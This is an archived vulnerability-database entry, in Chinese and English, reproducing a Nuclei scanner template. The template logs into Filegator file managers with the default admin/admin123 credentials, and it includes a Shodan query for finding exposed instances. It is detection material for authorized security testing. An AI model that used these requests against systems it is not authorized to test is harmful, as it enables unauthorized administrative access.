---
title: 'filegator-default-login: Filegator - Default-Login'
cve: ''
severity: 高危
type: ''
vendor: filegator
product: Filegator
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/filegator/filegator-default-login.yaml
biupoc_url: https://poc.biu.life/ti/6z7QWWX0hf5zTPrWiFkdWkesP2QGkVUjmaunICkiPcWcbKiILQSOsgFc9EdEEeHNR2fA-KPL38dSEXR7
references:
- https://s4e.io/tools/filegator-default-login-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://docs.filegator.io/accounts.html
- https://filegator.io/faq/
- https://docs.filegator.io/install.html
- https://github.com/filegator/filegator
- https://mariushosting.com/how-to-install-filegator-on-your-synology-nas/
---

# filegator-default-login: Filegator - Default-Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6z7QWWX0hf5zTPrWiFkdWkesP2QGkVUjmaunICkiPcWcbKiILQSOsgFc9EdEEeHNR2fA-KPL38dSEXR7) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Filegator
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: filegator-default-login

info:
  name: Filegator - Default-Login
  author: ritikchaddha
  severity: high
  reference:
    - https://serverpilot.io/docs/how-to-install-a-file-manager-on-your-server/#:~:text=You%20should%20see%20the%20FileGator,Password%3A%20admin123
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"FileGator"
  tags: filegator,default-login,misconfig,vuln

variables:
  username: "admin"
  password: "admin123"

http:
  - raw:
      - |
        GET /#/ HTTP/1.1
        Host: {{Hostname}}

      - |
        POST /?r=/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json
        X-Csrf-Token: {{csrf_token}}

        {"username":"{{username}}","password":"{{password}}"}

    host-redirects: true
    max-redirects: 2
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'role":"admin'
          - 'permissions":['
        condition: and

      - type: word
        part: header
        words:
          - application/json

      - type: status
        part: header_2
        status:
          - 200

    extractors:
      - type: kval
        name: csrf_token
        kval:
          - 'x_csrf_token'
        internal: true
# digest: 4a0a0047304502204b319c496a90ad82b6245dcd17228035a5743fc2395adf124aab3feb59616d1e022100e4b4ec18ed3369d32fecc2149f7115f69a7198adac9bd238444433fd56e1e5c1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_filegator-default-login-filegator-default-login.yaml`](../../pocs/2025/2025_filegator-default-login-filegator-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/filegator/filegator-default-login.yaml
- https://s4e.io/tools/filegator-default-login-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.1
- https://docs.filegator.io/accounts.html
- https://filegator.io/faq/
- https://docs.filegator.io/install.html
- https://github.com/filegator/filegator
- https://mariushosting.com/how-to-install-filegator-on-your-synology-nas/
